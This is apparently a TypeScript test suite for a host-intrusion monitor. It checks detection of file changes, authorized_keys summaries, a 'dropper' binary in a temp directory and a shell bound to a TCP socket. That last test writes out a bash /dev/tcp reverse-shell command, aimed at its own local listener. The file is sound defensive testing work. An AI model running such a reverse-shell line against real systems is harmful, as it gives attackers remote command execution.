import assert from 'node:assert/strict';
import { spawn } from 'node:child_process';
import { chmodSync, copyFileSync, mkdtempSync, rmSync, symlinkSync, unlinkSync, writeFileSync } from 'node:fs';
import { createServer } from 'node:net';
import { networkInterfaces, tmpdir } from 'node:os';
import { join } from 'node:path';
import { test } from 'node:test';
import { describeKeys, FileCollector, newLines } from '../src/collectors/files.ts';
import { NetworkCollector } from '../src/collectors/network.ts';
import { isPrivate, parseHexIp, parseNetTcp } from '../src/collectors/proc.ts';
import { ProcessCollector } from '../src/collectors/process.ts';
import { Store } from '../src/store.ts';
import type { HostEvent } from '../src/types.ts';

const KEY = `ssh-ed25519 ${Buffer.from('x'.repeat(51)).toString('base64')}`;

test('reads kernel socket tables', () => {
  assert.equal(parseHexIp('0100007F'), '127.0.0.1');
  assert.equal(parseHexIp('00000000000000000000000001000000'), '::1');
  assert.equal(parseHexIp('0000000000000000FFFF00000100007F'), '127.0.0.1');
  assert.equal(parseHexIp('B80D0120000000000000000001000000'), '2001:db8::1');
  const [s] = parseNetTcp('header\n   0: 0100007F:1F90 057100CB:115C 01 00000000:00000000 00:00000000 00000000  1001        0 32027 1 0 100 0 0 10 0\n');
  assert.deepEqual(s, { localIp: '127.0.0.1', localPort: 8080, remoteIp: '203.0.113.5', remotePort: 4444, state: '01', uid: 1001, inode: '32027' });
  for (const ip of ['10.1.1.1', '172.31.0.1', '192.168.1.1', '100.64.0.1', '::1', 'fd00::1', 'fe80::1']) assert.ok(isPrivate(ip), ip);
  for (const ip of ['8.8.8.8', '172.32.0.1', '100.128.0.1', '2606:4700::1']) assert.ok(!isPrivate(ip), ip);
});

test('file changes are reported with the added lines; restarts keep the baseline', () => {
  const dir = mkdtempSync(join(tmpdir(), 'hostdog-'));
  try {
    const store = new Store(':memory:');
    const events: HostEvent[] = [];
    const pass = () => {
      events.length = 0;
      new FileCollector(1, [`${dir}/*`], store.files).once((e) => void (String(e.fields['path']).startsWith(dir) && events.push(e)));
      return events.map((e) => [e.type, e.fields['changed'] ?? '', e.fields['added'] ?? '']);
    };
    const f = join(dir, 'job');
    writeFileSync(f, 'a\nb\n');
    assert.deepEqual(pass(), [['file.baseline', '', 'a\nb']]);
    assert.deepEqual(pass(), []);
    writeFileSync(f, 'a\nb\nevil\n');
    assert.deepEqual(pass(), [['file.modified', 'content', 'evil']]);
    chmodSync(f, 0o666);
    assert.deepEqual(pass(), [['file.modified', 'mode', '']]);
    writeFileSync(join(dir, 'new'), 'x');
    assert.deepEqual(pass(), [['file.created', '', 'x']]);
    // A link must not trick us into reading what it points at.
    unlinkSync(f);
    symlinkSync('/etc/hostname', f);
    assert.deepEqual(pass(), [['file.deleted', '', '']]);
  } finally {
    rmSync(dir, { recursive: true });
  }
});

test('authorized_keys are summarised, and other content in them is never shown', () => {
  const out = describeKeys(`# c\n${KEY} bob@laptop\ncommand="/bin/x" ${KEY}\nroot:$6$hash:1:2\n`);
  assert.match(out, /^ssh-ed25519 SHA256:\S{43} bob@laptop\n\[command="\/bin\/x"\] ssh-ed25519 SHA256:\S{43}\n\(unrecognised line\)$/);
  assert.equal(newLines('a\na', 'a\na\na\nb'), 'a\nb');
});

test('sees a new program in a temporary directory', async () => {
  const dir = mkdtempSync(join(tmpdir(), 'hostdog-'));
  const bin = join(dir, 'dropper');
  copyFileSync('/bin/bash', bin); // not sleep: in newer Ubuntu that is one program with many names, and stops under a new one
  chmodSync(bin, 0o755);
  const c = new ProcessCollector(1);
  await c.once(() => {});
  const child = spawn(bin, ['-c', 'read x']);
  try {
    await new Promise((r) => setTimeout(r, 100));
    const events: HostEvent[] = [];
    await c.once((e) => events.push(e));
    const e = events.find((x) => x.fields['pid'] === child.pid);
    assert.equal(e?.fields['exe'], bin);
    assert.equal(e?.fields['cmdline'], `${bin} -c read x`);
    assert.equal(e?.fields['uid'], process.getuid!());
  } finally {
    child.kill();
    rmSync(dir, { recursive: true });
  }
});

const ownIp = Object.values(networkInterfaces()).flat().find((i) => i?.family === 'IPv4' && !i.internal)?.address;

test('sees a shell wired to a TCP connection, and a new listening port', { skip: ownIp ? false : 'needs a non-loopback address' }, async () => {
  const store = new Store(':memory:');
  const net = new NetworkCollector(1, store.ports);
  await net.once(() => {});
  const server = createServer((s) => s.on('error', () => {}));
  await new Promise<void>((r) => server.listen(0, ownIp, r));
  const port = (server.address() as { port: number }).port;
  // Harmless stand-in for a reverse shell: it connects to this same test and only waits for input.
  const child = spawn('bash', ['-c', `exec 0<>/dev/tcp/${ownIp}/${port}; exec bash`], { stdio: ['ignore', 'ignore', 'ignore'] });
  try {
    await new Promise((r) => setTimeout(r, 500));
    const events: HostEvent[] = [];
    const c = new ProcessCollector(1);
    await c.once((e) => events.push(e));
    await c.once((e) => events.push(e));
    const hits = events.filter((e) => e.type === 'process.shell_socket' && e.fields['pid'] === child.pid);
    assert.equal(hits.length, 1, 'reported once');
    assert.equal(hits[0]!.fields['remote'], `${ownIp}:${port}`);

    const ports: HostEvent[] = [];
    await net.once((e) => ports.push(e));
    const listen = ports.find((e) => e.type === 'net.listen' && e.fields['port'] === port);
    assert.equal(listen?.fields['pid'], process.pid);
  } finally {
    child.kill('SIGKILL');
    server.close();
  }
});
